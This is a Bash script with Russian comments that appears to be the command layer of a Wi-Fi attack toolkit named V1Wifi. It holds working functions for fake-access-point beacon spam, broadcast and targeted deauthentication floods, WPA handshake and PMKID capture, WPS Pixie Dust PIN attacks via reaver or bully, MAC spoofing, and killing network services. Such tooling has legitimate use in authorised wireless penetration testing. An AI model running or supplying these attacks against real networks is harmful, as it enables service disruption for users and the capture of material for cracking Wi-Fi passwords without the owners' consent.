#!/bin/bash
# Общий Bash-обработчик команд для V1Wifi.
# Используется модулями из пакета v1wifi/ и напрямую из терминала.

set -u

# Список PID дочерних фоновых процессов для корректного завершения по Ctrl+C
CHILD_PIDS=()

cleanup_children() {
    if [ "${#CHILD_PIDS[@]}" -gt 0 ]; then
        echo ""
        echo "[*] Остановка дочерних процессов (${#CHILD_PIDS[@]})..."
        for pid in "${CHILD_PIDS[@]}"; do
            if kill -0 "$pid" 2>/dev/null; then
                kill -TERM "$pid" 2>/dev/null || true
            fi
        done
        sleep 0.4
        for pid in "${CHILD_PIDS[@]}"; do
            if kill -0 "$pid" 2>/dev/null; then
                kill -KILL "$pid" 2>/dev/null || true
            fi
        done
        wait 2>/dev/null || true
        CHILD_PIDS=()
    fi
}

trap cleanup_children INT TERM EXIT

require_cmd() {
    local cmd="$1"
    if ! command -v "$cmd" >/dev/null 2>&1; then
        echo "[!] Ошибка: утилита '$cmd' не найдена в PATH." >&2
        return 1
    fi
}

require_root() {
    if [ "${EUID:-$(id -u)}" -ne 0 ]; then
        echo "[!] Требуются права суперпользователя (запустите через sudo)." >&2
        return 1
    fi
}

set_iface_channel() {
    local iface="$1"
    local channel="$2"

    # Сначала пробуем современный iw (поддерживает 2.4 и 5 ГГц), затем iwconfig
    if command -v iw >/dev/null 2>&1; then
        if iw dev "$iface" set channel "$channel" 2>/dev/null; then
            return 0
        fi
    fi

    if command -v iwconfig >/dev/null 2>&1; then
        iwconfig "$iface" channel "$channel"
        return $?
    fi

    echo "[!] Не удалось переключить канал: не найдены iw/iwconfig." >&2
    return 1
}

usage() {
    cat <<'EOF'
Использование: ./bash.sh <команда> [аргументы]

Доступные команды:
  spammer <count> <ssid_prefix> <iface>
  deauth <bssid> <iface> <channel> [count] [client_mac]
  scanner <iface> [band] [output_prefix] [bssid] [channel]
  net_scan <iface> <duration_sec> <band> <output_prefix>
  handshake_capture <iface> <bssid> <channel> <output_prefix> [duration_sec]
  hcx_capture <iface> <channel_spec> <output_file> [duration_sec]
  monitor <1|2|3|start|stop|kill|toggle|restore> [iface]
  wps_scan <iface> [duration_sec] [band]
  pixie_check <iface> <bssid> <channel> [timeout_sec] [tool:auto|reaver|bully]
  mac_spoof <iface> [new_mac]
EOF
}

# Генерация тестовых точек доступа (beacon-фреймов) через airbase-ng
spammer() {
    local count="${1:-}"
    local name="${2:-}"
    local iface="${3:-}"

    if [ -z "$count" ] || [ -z "$name" ] || [ -z "$iface" ]; then
        echo "[!] Использование: spammer <count> <ssid_prefix> <iface>" >&2
        return 2
    fi

    require_root || return 1
    require_cmd airbase-ng || return 1

    echo "[*] Запуск создания $count фейковых сетей с префиксом '$name' на $iface (Ctrl+C для остановки)"

    for i in $(seq 1 "$count"); do
        local rand_mac rand_ch
        rand_mac=$(printf '02:%02X:%02X:%02X:%02X:%02X' \
            $((RANDOM % 256)) $((RANDOM % 256)) $((RANDOM % 256)) $((RANDOM % 256)) $((RANDOM % 256)))
        rand_ch=$((RANDOM % 11 + 1))

        airbase-ng -a "$rand_mac" -e "$name-$i" -c "$rand_ch" "$iface" </dev/null >/dev/null 2>&1 &
        CHILD_PIDS+=("$!")
    done

    wait || true
    pkill -TERM -f "airbase-ng.*$iface" 2>/dev/null || true
    sleep 0.3
    pkill -KILL -f "airbase-ng.*$iface" 2>/dev/null || true
    echo "[+] Генерация тестовых сетей остановлена (клиенты могут кэшировать SSID ~30-60с)."
}

# Отправка кадров деаутентификации (broadcast или конкретному клиенту)
deauth() {
    local bssid="${1:-}"
    local iface="${2:-}"
    local channel="${3:-}"
    local count="${4:-0}"
    local client_mac="${5:-}"

    if [ -z "$bssid" ] || [ -z "$iface" ] || [ -z "$channel" ]; then
        echo "[!] Использование: deauth <bssid> <iface> <channel> [count] [client_mac]" >&2
        return 2
    fi

    require_root || return 1
    require_cmd aireplay-ng || return 1

    echo "[*] Переключение $iface на канал $channel..."
    set_iface_channel "$iface" "$channel" || return 1

    if [ -n "$client_mac" ]; then
        echo "[*] Отправка deauth ($count пакетов, 0=бесконечно) от BSSID $bssid клиенту $client_mac на $iface"
        aireplay-ng --deauth "$count" -a "$bssid" -c "$client_mac" "$iface"
    else
        echo "[*] Отправка broadcast deauth ($count пакетов, 0=бесконечно) от BSSID $bssid на $iface"
        aireplay-ng --deauth "$count" -a "$bssid" "$iface"
    fi
}

# Мониторинг Wi-Fi эфира и опциональный захват трафика через airodump-ng
scanner() {
    local iface="${1:-}"
    local band="${2:-bg}"
    local output_prefix="${3:-}"
    local bssid="${4:-}"
    local channel="${5:-}"

    if [ -z "$iface" ]; then
        echo "[!] Использование: scanner <iface> [band] [output_prefix] [bssid] [channel]" >&2
        return 2
    fi

    require_root || return 1
    require_cmd airodump-ng || return 1

    local args=(--band "$band")
    if [ -n "$channel" ]; then
        args+=(--channel "$channel")
    fi
    if [ -n "$bssid" ]; then
        args+=(--bssid "$bssid")
    fi
    if [ -n "$output_prefix" ]; then
        echo "[*] Сохранение результатов захвата с префиксом: $output_prefix"
        args+=(-w "$output_prefix")
    fi

    echo "[*] Сканирование сетей на $iface (диапазон: $band)..."
    airodump-ng "${args[@]}" "$iface"
}

# Быстрое фоновое сканирование сетей в CSV для нумерованного выбора в Python
net_scan() {
    local iface="${1:-}"
    local duration="${2:-10}"
    local band="${3:-bg}"
    local output_prefix="${4:-}"

    if [ -z "$iface" ] || [ -z "$output_prefix" ]; then
        echo "[!] Использование: net_scan <iface> <duration_sec> <band> <output_prefix>" >&2
        return 2
    fi

    require_root || return 1
    require_cmd airodump-ng || return 1

    echo "[*] Сканирование Wi-Fi сетей на $iface ($duration сек, диапазон: $band)..."
    timeout --kill-after=2s --signal=INT "${duration}s" \
        airodump-ng --band "$band" --output-format csv --write-interval 1 -w "$output_prefix" "$iface" </dev/null >/dev/null 2>&1 || true
}

# Целевой захват 4-way Handshake через airodump-ng по BSSID и каналу
handshake_capture() {
    local iface="${1:-}"
    local bssid="${2:-}"
    local channel="${3:-}"
    local output_prefix="${4:-}"
    local duration="${5:-0}"

    if [ -z "$iface" ] || [ -z "$bssid" ] || [ -z "$channel" ] || [ -z "$output_prefix" ]; then
        echo "[!] Использование: handshake_capture <iface> <bssid> <channel> <output_prefix> [duration_sec]" >&2
        return 2
    fi

    require_root || return 1
    require_cmd airodump-ng || return 1

    echo "[*] Захват трафика для $bssid (CH $channel) на $iface -> $output_prefix*"
    if [ "$duration" -gt 0 ] 2>/dev/null; then
        timeout --signal=INT "${duration}s" \
            airodump-ng --bssid "$bssid" --channel "$channel" -w "$output_prefix" "$iface" || true
    else
        echo "[*] Нажмите Ctrl+C после появления 'WPA handshake' в правом верхнем углу."
        airodump-ng --bssid "$bssid" --channel "$channel" -w "$output_prefix" "$iface"
    fi
}

# Захват PMKID / EAPOL через hcxdumptool (v6+/v8 с суффиксом диапазона a/b)
hcx_capture() {
    local iface="${1:-}"
    local channel_spec="${2:-1a,6a,11a}"
    local output_file="${3:-}"
    local duration="${4:-30}"

    if [ -z "$iface" ] || [ -z "$output_file" ]; then
        echo "[!] Использование: hcx_capture <iface> <channel_spec> <output_file> [duration_sec]" >&2
        return 2
    fi

    require_root || return 1
    require_cmd hcxdumptool || return 1

    echo "[*] Запуск hcxdumptool на $iface (каналы: $channel_spec, ${duration}с) -> $output_file"
    timeout --signal=INT "${duration}s" \
        hcxdumptool -i "$iface" -c "$channel_spec" -w "$output_file" || true
}

# Управление режимом мониторинга (вкл/выкл/переключение) и остановка мешающих сервисов
monitor() {
    local action="${1:-}"
    local iface="${2:-}"

    require_root || return 1

    case "$action" in
        1|start)
            if [ -z "$iface" ]; then
                echo "[!] Укажите имя интерфейса для включения режима мониторинга." >&2
                return 2
            fi
            echo "[*] Включение режима мониторинга на $iface..."
            if command -v airmon-ng >/dev/null 2>&1; then
                if airmon-ng start "$iface"; then
                    return 0
                fi
            fi
            # Резервный способ через ip + iw, если airmon-ng недоступен или дал сбой
            require_cmd ip || return 1
            require_cmd iw || return 1
            ip link set dev "$iface" down && iw dev "$iface" set type monitor && ip link set dev "$iface" up
            ;;
        2|stop)
            if [ -z "$iface" ]; then
                echo "[!] Укажите имя интерфейса для выключения режима мониторинга." >&2
                return 2
            fi
            echo "[*] Выключение режима мониторинга на $iface..."
            if command -v airmon-ng >/dev/null 2>&1; then
                if airmon-ng stop "$iface"; then
                    return 0
                fi
            fi
            require_cmd ip || return 1
            require_cmd iw || return 1
            ip link set dev "$iface" down && iw dev "$iface" set type managed && ip link set dev "$iface" up
            ;;
        toggle)
            if [ -z "$iface" ]; then
                echo "[!] Укажите имя интерфейса для переключения режима." >&2
                return 2
            fi
            require_cmd iw || return 1
            if iw dev "$iface" info 2>/dev/null | grep -q "type monitor"; then
                monitor stop "$iface"
            else
                monitor start "$iface"
            fi
            ;;
        3|kill)
            require_cmd airmon-ng || return 1
            echo "[*] Завершение конфликтующих сетевых процессов (airmon-ng check kill)..."
            airmon-ng check kill
            ;;
        restore)
            if command -v systemctl >/dev/null 2>&1; then
                echo "[*] Запуск сетевых служб (NetworkManager / wpa_supplicant)..."
                systemctl start wpa_supplicant 2>/dev/null || true
                systemctl start NetworkManager 2>/dev/null || true
            else
                echo "[!] systemctl не найден, перезапустите NetworkManager вручную."
            fi
            ;;
        *)
            echo "[!] Неверное действие: '$action'. Используйте 1 (start), 2 (stop), toggle, 3 (kill) или restore." >&2
            return 2
            ;;
    esac
}

# Поиск WPS-сетей в течение заданного времени с помощью wash
wps_scan() {
    local iface="${1:-}"
    local duration="${2:-15}"
    local band="${3:-}"

    if [ -z "$iface" ]; then
        echo "[!] Использование: wps_scan <iface> [duration_sec] [band]" >&2
        return 2
    fi

    require_root || return 1
    require_cmd wash || return 1

    local args=(-i "$iface" -j)
    if [ "$band" = "2" ] || [ "$band" = "2g" ]; then
        args+=(-2)
    elif [ "$band" = "5" ] || [ "$band" = "5g" ]; then
        args+=(-5)
    fi

    echo "[*] Поиск сетей с WPS на $iface ($duration сек)..." >&2
    if command -v stdbuf >/dev/null 2>&1; then
        timeout --kill-after=2s --signal=INT "${duration}s" stdbuf -oL wash "${args[@]}" </dev/null || true
    else
        timeout --kill-after=2s --signal=INT "${duration}s" wash "${args[@]}" </dev/null || true
    fi
}

# Автоматическая проверка уязвимости WPS Pixie Dust через reaver или bully
pixie_check() {
    local iface="${1:-}"
    local bssid="${2:-}"
    local channel="${3:-}"
    local timeout_sec="${4:-45}"
    local tool="${5:-auto}"

    if [ -z "$iface" ] || [ -z "$bssid" ] || [ -z "$channel" ]; then
        echo "[!] Использование: pixie_check <iface> <bssid> <channel> [timeout_sec] [tool]" >&2
        return 2
    fi

    require_root || return 1

    if [ "$tool" = "auto" ]; then
        if command -v reaver >/dev/null 2>&1; then
            tool="reaver"
        elif command -v bully >/dev/null 2>&1; then
            tool="bully"
        else
            echo "[!] Не найдены ни reaver, ни bully для проверки Pixie Dust." >&2
            return 1
        fi
    fi

    if ! command -v pixiewps >/dev/null 2>&1; then
        echo "[!] Предупреждение: утилита 'pixiewps' не установлена — расчёт PIN невозможен." >&2
    fi

    if [ "$tool" = "reaver" ]; then
        require_cmd reaver || return 1
        echo "[*] Проверка Pixie Dust (reaver -K 1) для $bssid на канале $channel (таймаут ${timeout_sec}с)..."
        timeout --kill-after=2s --signal=INT "${timeout_sec}s" reaver -i "$iface" -b "$bssid" -c "$channel" -K 1 -vv -N </dev/null || true
    elif [ "$tool" = "bully" ]; then
        require_cmd bully || return 1
        echo "[*] Проверка Pixie Dust (bully -d) для $bssid на канале $channel (таймаут ${timeout_sec}с)..."
        timeout --kill-after=2s --signal=INT "${timeout_sec}s" bully "$iface" -b "$bssid" -c "$channel" -d -v 3 </dev/null || true
    else
        echo "[!] Неизвестный инструмент Pixie Dust: '$tool' (ожидается auto, reaver или bully)." >&2
        return 2
    fi
}

# Смена MAC-адреса беспроводного интерфейса (случайного или заданного)
mac_spoof() {
    local iface="${1:-}"
    local new_mac="${2:-}"

    if [ -z "$iface" ]; then
        echo "[!] Использование: mac_spoof <iface> [new_mac]" >&2
        return 2
    fi

    require_root || return 1
    require_cmd ip || return 1

    echo "[*] Перевод $iface в состояние down..."
    ip link set dev "$iface" down || return 1

    if command -v macchanger >/dev/null 2>&1; then
        if [ -n "$new_mac" ]; then
            macchanger -m "$new_mac" "$iface"
        else
            macchanger -r "$iface"
        fi
    else
        if [ -z "$new_mac" ]; then
            new_mac=$(printf '02:%02x:%02x:%02x:%02x:%02x' \
                $((RANDOM % 256)) $((RANDOM % 256)) $((RANDOM % 256)) $((RANDOM % 256)) $((RANDOM % 256)))
        fi
        ip link set dev "$iface" address "$new_mac"
    fi

    local status=$?
    echo "[*] Поднятие интерфейса $iface..."
    ip link set dev "$iface" up || return 1
    return "$status"
}

if [ "${BASH_SOURCE[0]}" = "$0" ]; then
    FUNC="${1:-}"
    if [ -z "$FUNC" ] || [ "$FUNC" = "-h" ] || [ "$FUNC" = "--help" ]; then
        usage
        exit 0
    fi
    shift

    if declare -F "$FUNC" >/dev/null 2>&1; then
        "$FUNC" "$@"
    else
        echo "[!] Неизвестная команда: '$FUNC'" >&2
        usage >&2
        exit 2
    fi
fi
